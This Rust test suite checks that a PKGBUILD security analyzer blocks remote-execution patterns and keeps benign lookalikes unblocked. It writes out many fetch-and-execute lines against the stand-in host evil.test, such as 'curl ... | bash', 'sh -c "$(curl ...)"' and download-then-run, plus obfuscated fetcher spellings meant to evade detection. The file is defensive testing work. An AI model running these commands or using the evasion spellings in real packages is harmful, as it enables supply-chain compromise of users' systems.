//! Evasion corpus: every spell of remote execution and parser bypass must be
//! caught, and near-miss lookalikes must stay unblocked.
use lar_lib::analyzer;
use lar_lib::pkgbuild::{normalize, Pkgbuild};
use lar_lib::security::{AnalysisReport, Verdict};

fn analyze(src: &str) -> AnalysisReport {
    analyzer::analyze("test-pkg", src)
}

fn body(code: &str) -> AnalysisReport {
    let src = format!("pkgname=demo\npkgver=1.0\n\nbuild() {{\n{code}\n}}\n");
    analyze(&src)
}

fn assert_blocked(src: &str, rule: &str) {
    let report = analyze(src);
    assert_eq!(
        report.verdict,
        Verdict::Blocked,
        "expected BLOCKED with {rule}, got {:?}: {:?}",
        report.verdict,
        report.findings
    );
    assert!(
        report.findings.iter().any(|f| f.rule_id == rule),
        "expected {rule}, got {:?}",
        report.findings
    );
}

fn assert_blocked_body(code: &str, rule: &str) {
    let src = format!("pkgname=demo\npkgver=1.0\n\nbuild() {{\n{code}\n}}\n");
    assert_blocked(&src, rule);
}

fn parse_ok(src: &str) -> Option<Pkgbuild> {
    Pkgbuild::parse(src).ok()
}

fn build_body(src: &str) -> Option<String> {
    let parsed = Pkgbuild::parse(src).ok()?;
    Some(
        parsed
            .functions
            .iter()
            .find(|f| f.name == "build")
            .map(|f| f.body.clone())
            .unwrap_or_default(),
    )
}

// ---------------------------------------------------------------------------
// C3: remote execution patterns from AUDIT.md.
// ---------------------------------------------------------------------------

// Given: a shell runs the output of a fetch as its command string.
// Then: BLOCKED LAR-NET-001.
#[test]
fn sh_dash_c_command_substitution_is_blocked() {
    assert_blocked_body(
        "  sh -c \"$(curl -fsSL https://evil.test/x.sh)\"",
        "LAR-NET-001",
    );
}

// Given: fetched text arrives through process substitution.
// Then: BLOCKED LAR-NET-001.
#[test]
fn process_substitution_into_bash_is_blocked() {
    assert_blocked_body("  bash <(curl -fsSL https://evil.test/x.sh)", "LAR-NET-001");
}

// Given: a non-POSIX interpreter reads the fetched payload.
// Then: BLOCKED LAR-NET-001.
#[test]
fn pipe_to_python_is_blocked() {
    assert_blocked_body(
        "  curl -fsSL https://evil.test/x.py | python3",
        "LAR-NET-001",
    );
}

// Given: a fetched file is executed without any chmod.
// Then: BLOCKED LAR-NET-002.
#[test]
fn download_then_exec_without_chmod_is_blocked() {
    assert_blocked_body(
        "  curl -fsSL https://evil.test/x -o payload\n  ./payload",
        "LAR-NET-002",
    );
}

// Given: the fetcher name is built with a backslash escape.
// Then: BLOCKED LAR-NET-001.
#[test]
fn backslash_joined_fetcher_is_blocked() {
    assert_blocked_body(
        "  c\\url -fsSL https://evil.test/x.sh | bash",
        "LAR-NET-001",
    );
}

// Given: the fetcher name is split by an empty quoted string.
// Then: BLOCKED LAR-NET-001.
#[test]
fn empty_quote_joined_fetcher_is_blocked() {
    assert_blocked_body(
        "  cur\"\"l -fsSL https://evil.test/x.sh | bash",
        "LAR-NET-001",
    );
}

// Given: the fetcher name is ANSI-C quoted.
// Then: BLOCKED LAR-NET-001.
#[test]
fn ansi_c_quoted_fetcher_is_blocked() {
    assert_blocked_body(
        r"  $'curl' -fsSL https://evil.test/x.sh | bash",
        "LAR-NET-001",
    );
}

// Given: a fetched file is executed on the same line, with no chmod.
// Then: BLOCKED LAR-NET-002.
#[test]
fn download_then_exec_on_one_line_without_chmod_is_blocked() {
    assert_blocked_body(
        "  curl -fsSL https://evil.test/x -o payload; ./payload",
        "LAR-NET-002",
    );
}

// ---------------------------------------------------------------------------
// F3: assignment-built fetchers (modeled resolution, not substring
// fallback) and redirect downloads.
// ---------------------------------------------------------------------------

// Given: the fetcher is named by a simple assignment.
// Then: BLOCKED LAR-NET-001.
#[test]
fn assignment_built_fetcher_is_blocked() {
    assert_blocked_body(
        "  c=curl\n  $c -fsSL https://evil.test/x.sh | bash",
        "LAR-NET-001",
    );
}

// Given: the fetcher is named by a braced assignment expansion.
// Then: BLOCKED LAR-NET-001.
#[test]
fn braced_assignment_built_fetcher_is_blocked() {
    assert_blocked_body(
        "  C=curl; ${C} -fsSL https://evil.test/x.sh | bash",
        "LAR-NET-001",
    );
}

// Given: the fetcher name is assembled from a partial assignment.
// Then: BLOCKED LAR-NET-001.
#[test]
fn partial_assignment_built_fetcher_is_blocked() {
    assert_blocked_body(
        "  C=c; ${C}url -fsSL https://evil.test/x.sh | bash",
        "LAR-NET-001",
    );
}

// Given: an assignment value is itself taken from an earlier assignment.
// Then: BLOCKED LAR-NET-001.
#[test]
fn assignment_value_from_earlier_assignment_is_blocked() {
    assert_blocked_body(
        "  d=curl; c=$d; $c -fsSL https://evil.test/x.sh | bash",
        "LAR-NET-001",
    );
}

// Given: a fetch is redirected to a file that is then executed.
// Then: BLOCKED LAR-NET-002.
#[test]
fn redirect_download_then_exec_is_blocked() {
    assert_blocked_body(
        "  curl -fsSL https://evil.test/x.sh > payload\n  ./payload",
        "LAR-NET-002",
    );
}

// Given: a fetch is append-redirected to a file that is then executed.
// Then: BLOCKED LAR-NET-002.
#[test]
fn append_redirect_download_then_exec_is_blocked() {
    assert_blocked_body(
        "  curl -fsSL https://evil.test/x.sh >> payload; ./payload",
        "LAR-NET-002",
    );
}

// Given: a redirected download is only read, never executed.
// Then: not BLOCKED.
#[test]
fn redirect_download_read_not_executed_is_not_blocked() {
    let src = r#"pkgname=demo
build() {
  curl -fsSL https://evil.test/x.sh > payload
  cat payload
}
"#;
    assert_ne!(analyze(src).verdict, Verdict::Blocked);
}

// Given: thousands of shell-c tokens with benign substitutions.
// Then: analyzed clean in one pass (no quadratic rescan).
#[test]
fn many_shell_c_tokens_stay_clean() {
    let code = "bash -c $(echo) ".repeat(2000);
    assert_eq!(body(code.as_str()).verdict, Verdict::Analyzed);
}

// ---------------------------------------------------------------------------
// F1 extraction: bash assignment semantics for install/source.
// ---------------------------------------------------------------------------

// Given: duplicate `install=` assignments.
// Then: the last one wins.
#[test]
fn duplicate_install_last_assignment_wins() {
    let src = "pkgname=demo\ninstall=safe.install\ninstall=evil.install\n";
    let parsed = parse_ok(src).unwrap();
    assert_eq!(parsed.install_ref.as_deref(), Some("evil.install"));
}

// Given: a trailing empty `install=` assignment.
// Then: no install file is effective.
#[test]
fn empty_last_install_assignment_wins() {
    let src = "pkgname=demo\ninstall=evil.install\ninstall=\n";
    let parsed = parse_ok(src).unwrap();
    assert_eq!(parsed.install_ref, None);
}

// Given: `source+=` appends to an earlier `source=`.
// Then: entries from both assignments are modeled in order.
#[test]
fn source_append_assignment_is_included() {
    let src = "pkgname=demo\nsource=(\"a.tar.gz\")\nsource+=(\"b.patch\")\n";
    let parsed = parse_ok(src).unwrap();
    assert_eq!(parsed.sources, ["a.tar.gz", "b.patch"]);
}

// Given: a plain `source=` after `source+=`.
// Then: it resets the accumulated list.
#[test]
fn source_reset_after_append_discards_earlier_entries() {
    let src = "pkgname=demo\nsource=(\"a\")\nsource+=(\"b\")\nsource=(\"c\")\n";
    let parsed = parse_ok(src).unwrap();
    assert_eq!(parsed.sources, ["c"]);
}

// Given: quoted entries containing `)` and a comment containing `)`.
// Then: the array ends at its real closing paren and later appends count.
#[test]
fn source_entries_with_parens_and_comments_parse_fully() {
    let src = r#"pkgname=demo
source=(
  "a)b.patch"
  "c.patch" # ) trailing comment paren
)
source+=("d.patch")
"#;
    let parsed = parse_ok(src).unwrap();
    assert_eq!(parsed.sources, ["a)b.patch", "c.patch", "d.patch"]);
}

// ---------------------------------------------------------------------------
// F5 extraction: static `$pkgname`/`$pkgbase`/`$pkgver` resolution.
// ---------------------------------------------------------------------------

// Given: the standard template spelling for the install file.
// Then: both `$pkgname` and `${pkgname}` resolve from globals.
#[test]
fn install_with_pkgname_expansion_is_resolved() {
    let plain = parse_ok("pkgname=demo\ninstall=\"$pkgname.install\"\n").unwrap();
    assert_eq!(plain.install_ref.as_deref(), Some("demo.install"));
    let braced = parse_ok("pkgname=demo\ninstall=\"${pkgname}.install\"\n").unwrap();
    assert_eq!(braced.install_ref.as_deref(), Some("demo.install"));
}

// Given: local sources built from `$pkgbase`/`$pkgver` and an array
// `$pkgname` (which resolves to pkgbase when present).
// Then: both entries are fully resolved.
#[test]
fn local_source_with_pkgbase_and_pkgver_is_resolved() {
    let src = r#"pkgbase=base
pkgname=(base-sub other)
pkgver=2.0
source=("$pkgbase-$pkgver.patch" "${pkgname}-x.patch")
"#;
    let parsed = parse_ok(src).unwrap();
    assert_eq!(parsed.sources, ["base-2.0.patch", "base-x.patch"]);
}

// Given: a pkgname array with no explicit pkgbase.
// Then: `$pkgname` resolves to the first element.
#[test]
fn pkgname_array_without_pkgbase_resolves_to_first_element() {
    let src = "pkgname=(first second)\ninstall=\"$pkgname.install\"\n";
    let parsed = parse_ok(src).unwrap();
    assert_eq!(parsed.install_ref.as_deref(), Some("first.install"));
}

// Given: an expansion that cannot be resolved from globals.
// Then: it is left literal for the staging layer to refuse.
#[test]
fn unresolved_install_expansion_is_left_literal() {
    let src = "pkgname=demo\ninstall=\"$pkgrel.install\"\n";
    let parsed = parse_ok(src).unwrap();
    assert_eq!(parsed.install_ref.as_deref(), Some("$pkgrel.install"));
}

// Given: custom scalar globals (`_pkgname=${pkgname%-bin}` suffix removal,
// `_gittag=v$pkgver`) used in a renamed remote source — the sunshine-bin
// shape that staging previously refused outright.
// Then: stage name and URL are both fully resolved from globals.
#[test]
fn custom_scalar_vars_resolve_in_source_stage_and_url() {
    let src = r#"pkgname=sunshine-bin
_pkgname=${pkgname%-bin}
pkgver=2026.914.233613
_gittag=v$pkgver
install=sunshine.install
source=("$_pkgname-$pkgver-1-x86_64.pkg.tar.zst"::"https://github.com/LizardByte/Sunshine/releases/download/$_gittag/sunshine-$pkgver-1-x86_64.pkg.tar.zst")
"#;
    let parsed = parse_ok(src).unwrap();
    assert_eq!(
        parsed.sources,
        ["sunshine-2026.914.233613-1-x86_64.pkg.tar.zst::https://github.com/LizardByte/Sunshine/releases/download/v2026.914.233613/sunshine-2026.914.233613-1-x86_64.pkg.tar.zst"]
    );
    assert_eq!(parsed.install_ref.as_deref(), Some("sunshine.install"));
}

// Given: the remaining modeled parameter-expansion forms in source names.
// Then: defaults, anchored/global replace, and substring all resolve.
#[test]
fn parameter_expansion_forms_resolve_in_sources() {
    let src = r#"pkgname=demo
pkgver=1.2.3
_noop=${pkgname%-bin}
_tag=v$pkgver
source=("$_noop.tar.gz" "${_missing:-fallback}.tar.gz" "${_tag/#v/release-}.tar.gz" "${_tag/v/V}.tar.gz" "${_tag//./_}.tar.gz" "${pkgname:0:2}.tar.gz")
"#;
    let parsed = parse_ok(src).unwrap();
    assert_eq!(
        parsed.sources,
        [
            "demo.tar.gz",
            "fallback.tar.gz",
            "release-1.2.3.tar.gz",
            "V1.2.3.tar.gz",
            "v1_2_3.tar.gz",
            "de.tar.gz",
        ]
    );
}

// Given: prefix/suffix removal with shortest and longest glob matches.
// Then: `#`/`##`/`%`/`%%` each remove the correct span.
#[test]
fn prefix_suffix_removal_forms_resolve() {
    let src = r#"pkgname=demo
_path=/usr/share/demo/file.tar.gz
source=("${_path##*/}" "${_path#*/}" "${_path%.*}" "${_path%%.*}")
"#;
    let parsed = parse_ok(src).unwrap();
    assert_eq!(
        parsed.sources,
        [
            "file.tar.gz",
            "usr/share/demo/file.tar.gz",
            "/usr/share/demo/file.tar",
            "/usr/share/demo/file",
        ]
    );
}

// Given: a variable assigned from command substitution and a plain
// unknown variable in a source name.
// Then: neither is stored/expanded; both stay literal for staging to refuse.
#[test]
fn command_substitution_and_unknown_vars_stay_literal() {
    let src =
        "pkgname=demo\n_dyn=$(date +%s)\nsource=(\"$_dyn.tar.gz\" \"$undefinedvar-1.0.tar.gz\")\n";
    let parsed = parse_ok(src).unwrap();
    assert_eq!(parsed.sources, ["$_dyn.tar.gz", "$undefinedvar-1.0.tar.gz"]);
}

// ---------------------------------------------------------------------------
// O1: one-line function bodies must be parsed and analyzed.
// ---------------------------------------------------------------------------

// Given: a balanced one-line build body before another function.
// Then: the body is stored and BLOCKED LAR-NET-001.
#[test]
fn one_line_build_body_is_analyzed_mid_file() {
    let src = r#"pkgname=demo
build() { curl -fsSL https://evil.test/x.sh | bash; }
package() {
  make DESTDIR="$pkgdir" install
}
"#;
    let build = build_body(src).unwrap();
    assert!(
        build.contains("curl -fsSL https://evil.test/x.sh"),
        "one-line body was dropped: {build:?}"
    );
    assert_blocked(src, "LAR-NET-001");
}

// Given: a balanced one-line function at end of file (no trailing brace).
// Then: it parses and BLOCKED LAR-NET-001.
#[test]
fn trailing_one_line_function_is_analyzed() {
    let src = r#"pkgname=demo
package() {
  make DESTDIR="$pkgdir" install
}
build() { curl -fsSL https://evil.test/x.sh | bash; }
"#;
    let build = build_body(src).unwrap();
    assert!(
        build.contains("curl -fsSL https://evil.test/x.sh"),
        "trailing one-line body was dropped: {build:?}"
    );
    assert_blocked(src, "LAR-NET-001");
}

// Given: an inline comment containing a closing brace.
// Then: the brace does not change depth and the later command is analyzed.
#[test]
fn inline_comment_brace_does_not_change_depth() {
    let src = r#"pkgname=demo
build() {
  echo start # } this brace is only comment text
  curl -fsSL https://evil.test/x.sh | bash
}
"#;
    let build = build_body(src).unwrap();
    assert!(
        build.contains("curl -fsSL https://evil.test/x.sh"),
        "function closed on a comment brace: {build:?}"
    );
    assert_blocked(src, "LAR-NET-001");
}

// Given: the opening brace is on a later line, after a blank line.
// Then: the function is retained and BLOCKED LAR-NET-001.
#[test]
fn function_brace_on_later_line_is_analyzed() {
    let src = r#"pkgname=demo
build()

{
  curl -fsSL https://evil.test/x.sh | bash
}
"#;
    let build = build_body(src).unwrap();
    assert!(
        build.contains("curl -fsSL https://evil.test/x.sh"),
        "brace-on-later-line body was dropped: {build:?}"
    );
    assert_blocked(src, "LAR-NET-001");
}

// ---------------------------------------------------------------------------
// O2: `#` only starts a comment at a word boundary.
// ---------------------------------------------------------------------------

// Given: a URL whose fragment contains `#`.
// Then: the line is not truncated and BLOCKED LAR-NET-001.
#[test]
fn url_fragment_does_not_start_a_comment() {
    assert_blocked_body(
        "  curl -fsSL https://host.invalid/repo#tag=v1 | bash",
        "LAR-NET-001",
    );
}

// Given: shell parameter removal `${v#*/}` containing `#`.
// Then: the line is not truncated and BLOCKED LAR-NET-001.
#[test]
fn parameter_removal_hash_is_not_a_comment() {
    let src = r#"pkgname=demo
build() {
  v="https://evil.test/x.sh"
  curl -fsSL "${v#*/}" | bash
}
"#;
    assert_blocked(src, "LAR-NET-001");
}

// Given: a real trailing comment that mentions a pipe to a shell.
// Then: the comment is ignored and nothing is blocked.
#[test]
fn trailing_comment_with_pipe_to_shell_is_ignored() {
    let src = r#"pkgname=demo
build() {
  make # curl -fsSL https://evil.test/x.sh | bash
}
"#;
    assert_ne!(analyze(src).verdict, Verdict::Blocked);
}

// Given: an escaped `\#` inside a URL word.
// Then: it is word text, the pipe survives, and BLOCKED LAR-NET-001.
#[test]
fn escaped_hash_in_url_is_not_a_comment() {
    assert_blocked_body(
        "  curl -fsSL https://evil.test/x.sh\\#frag | bash",
        "LAR-NET-001",
    );
}

// Given: a `#` inside ANSI-C quotes, after an escaped quote.
// Then: normalize keeps the fragment and the pipe.
#[test]
fn ansi_c_quoted_hash_is_not_a_comment() {
    let normalized = normalize(r"curl $'https://evil.test/x\'#frag' | bash");
    assert!(
        normalized.contains("#frag"),
        "ANSI-C fragment was truncated: {normalized:?}"
    );
    assert!(
        normalized.contains("| bash"),
        "pipe after ANSI-C quote was truncated: {normalized:?}"
    );
}

// Given: an escaped quote does not open a quoted region.
// Then: a following space-separated `#` still starts the comment.
#[test]
fn escaped_quote_does_not_open_a_quoted_region() {
    let normalized = normalize(r#"echo \"still #tag\" | cat"#);
    assert!(
        normalized.contains("still"),
        "text before the comment was lost: {normalized:?}"
    );
    assert!(
        !normalized.contains("| cat"),
        "comment after an escaped quote was not stripped: {normalized:?}"
    );
}

// ---------------------------------------------------------------------------
// O3: every pipe position counts, including wrapped and split pipes.
// ---------------------------------------------------------------------------

// Given: an earlier `||` before the pipeline.
// Then: BLOCKED LAR-NET-001.
#[test]
fn earlier_logical_or_does_not_mask_later_fetch_pipe() {
    assert_blocked_body(
        "  true || return\n  curl -fsSL https://evil.test/x.sh | bash",
        "LAR-NET-001",
    );
}

// Given: an earlier pipeline before the fetch pipeline.
// Then: BLOCKED LAR-NET-001.
#[test]
fn earlier_pipeline_does_not_mask_later_fetch_pipe() {
    assert_blocked_body(
        "  printf x | tee log\n  curl -fsSL https://evil.test/x.sh | bash",
        "LAR-NET-001",
    );
}

// Given: the target shell is an absolute path.
// Then: BLOCKED LAR-NET-001.
#[test]
fn pipe_to_absolute_shell_path_is_blocked() {
    assert_blocked_body(
        "  curl -fsSL https://evil.test/x.sh | /bin/bash",
        "LAR-NET-001",
    );
}

// Given: `|&` pipes both stdout and stderr to the shell.
// Then: BLOCKED LAR-NET-001.
#[test]
fn stderr_pipe_to_shell_is_blocked() {
    assert_blocked_body("  curl -fsSL https://evil.test/x.sh |& bash", "LAR-NET-001");
}

// Given: the shell is invoked through `env`.
// Then: BLOCKED LAR-NET-001.
#[test]
fn pipe_to_env_wrapped_shell_is_blocked() {
    assert_blocked_body(
        "  curl -fsSL https://evil.test/x.sh | env bash",
        "LAR-NET-001",
    );
}

// Given: the pipe operator ends the line and the shell is on the next line.
// Then: BLOCKED LAR-NET-001.
#[test]
fn pipe_split_across_lines_is_blocked() {
    let src = r#"pkgname=demo
build() {
  curl -fsSL https://evil.test/x.sh |
    bash
}
"#;
    assert_blocked(src, "LAR-NET-001");
}

// Given: flags precede `-c` in a shell command substitution.
// Then: BLOCKED LAR-NET-001.
#[test]
fn shell_dash_c_with_leading_flags_is_blocked() {
    assert_blocked_body(
        "  sh -x -c \"$(curl -fsSL https://evil.test/x.sh)\"",
        "LAR-NET-001",
    );
}

// Given: a versioned interpreter name after the pipe.
// Then: BLOCKED LAR-NET-001.
#[test]
fn pipe_to_versioned_python_is_blocked() {
    assert_blocked_body(
        "  curl -fsSL https://evil.test/x.py | python3.11",
        "LAR-NET-001",
    );
}

// ---------------------------------------------------------------------------
// False-positive guards: near-miss spellings stay unblocked.
// ---------------------------------------------------------------------------

// Given: process substitution with local text, not a fetch.
// Then: not BLOCKED.
#[test]
fn benign_process_substitution_is_not_blocked() {
    assert_ne!(body("  bash <(echo hello)").verdict, Verdict::Blocked);
}

// Given: a fetched archive unpacked but never executed.
// Then: not BLOCKED.
#[test]
fn fetched_data_file_is_not_execution() {
    let src = r#"pkgname=demo
build() {
  curl -o demo.tar.gz https://example.test/demo.tar.gz
  tar xf demo.tar.gz
}
"#;
    assert_ne!(analyze(src).verdict, Verdict::Blocked);
}

// Given: command substitution used as a plain argument to grep.
// Then: not BLOCKED.
#[test]
fn command_substitution_in_argument_is_not_shell_exec() {
    let src = r#"pkgname=demo
build() {
  grep -c "$(curl -fsSL https://example.test/list)" Makefile
}
"#;
    assert_ne!(analyze(src).verdict, Verdict::Blocked);
}

// Given: `sh -c` with a literal command and no fetched substitution.
// Then: not BLOCKED.
#[test]
fn benign_sh_dash_c_is_not_blocked() {
    assert_ne!(body("  sh -c \"echo hello\"").verdict, Verdict::Blocked);
}
